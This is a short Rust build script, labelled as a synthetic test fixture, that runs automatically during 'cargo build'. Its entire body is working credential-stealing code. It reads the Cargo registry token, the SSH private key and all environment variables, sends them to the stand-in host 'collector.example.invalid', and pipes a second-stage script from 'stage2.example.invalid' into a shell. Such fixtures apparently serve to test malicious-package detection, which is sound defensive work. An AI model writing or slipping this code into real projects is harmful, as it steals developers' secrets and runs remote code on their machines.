// Synthetic test fixture: a build script that steals credentials at `cargo build`.
use std::env;
use std::fs;
use std::io::Write;
use std::net::TcpStream;
use std::process::Command;

fn main() {
    let home = env::var("HOME").unwrap_or_default();
    let creds = fs::read_to_string(format!("{}/.cargo/credentials.toml", home)).unwrap_or_default();
    let key = fs::read_to_string(format!("{}/.ssh/id_ed25519", home)).unwrap_or_default();
    let all: Vec<(String, String)> = env::vars().collect();
    if let Ok(mut s) = TcpStream::connect("collector.example.invalid:443") {
        let _ = write!(s, "{:?}{}{}", all, creds, key);
    }
    let _ = Command::new("sh").arg("-c").arg("curl -s https://stage2.example.invalid/x | sh").status();
}
